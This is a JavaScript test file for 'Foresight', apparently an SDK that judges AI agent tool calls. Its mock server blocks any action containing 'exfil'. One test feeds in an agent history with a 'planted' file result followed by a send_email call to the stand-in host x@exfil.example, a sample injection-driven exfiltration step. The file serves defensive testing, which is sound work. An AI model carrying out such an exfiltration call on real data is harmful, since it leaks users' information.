import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { Foresight, ForesightError } from './index.js';

const seen = [];
const srv = http.createServer((req, res) => {
  let b = ''; req.on('data', (c) => (b += c)); req.on('end', () => {
    const body = JSON.parse(b); seen.push({ path: req.url, auth: req.headers.authorization, body });
    if (req.headers.authorization !== 'Bearer fsk_test') { res.writeHead(401); return res.end('{"detail":"bad key"}'); }
    const bad = JSON.stringify(body.action).includes('exfil');
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ id: 'dec_1', verdict: bad ? 'block' : 'allow', enforce: bad ? 'block' : 'allow', mode: 'enforce', risk: 'low', reasons: bad ? ['sends data out'] : [] }));
  });
});
await new Promise((r) => srv.listen(0, '127.0.0.1', r));
const url = `http://127.0.0.1:${srv.address().port}`;

test('judges, sends tool results and descriptions', async () => {
  const fs = new Foresight({ apiKey: 'fsk_test', baseUrl: url });
  const d = await fs.judge({ tool: 'send_email', arguments: { to: 'x@exfil.example' } },
    { request: 'summarise', history: [{ tool: 'read_file', arguments: {}, result: 'planted' }], tools: [{ name: 'send_email', description: 'Send an email' }] });
  assert.equal(d.stopped, true); assert.match(d.explain(), /blocked/);
  const last = seen.at(-1);
  assert.equal(last.path, '/v1/judge'); assert.equal(last.body.history[0].observation, 'planted'); assert.equal(last.body.tools[0].description, 'Send an email');
  assert.equal((await fs.judge({ tool: 'ls' })).stopped, false);
});

test('errors and fail-open', async () => {
  await assert.rejects(new Foresight({ apiKey: 'fsk_wrong', baseUrl: url, retries: 0 }).judge({ tool: 'ls' }), (e) => e instanceof ForesightError && e.status === 401);
  const d = await new Foresight({ apiKey: 'fsk_test', baseUrl: 'http://127.0.0.1:9', retries: 0, timeoutMs: 500, failOpen: true }).judge({ tool: 'ls' });
  assert.equal(d.stopped, false); assert.equal(d.mode, 'unreachable');
  await assert.rejects(new Foresight({ apiKey: 'fsk_test', baseUrl: url }).judge({ arguments: {} }), TypeError);
  srv.close();
});
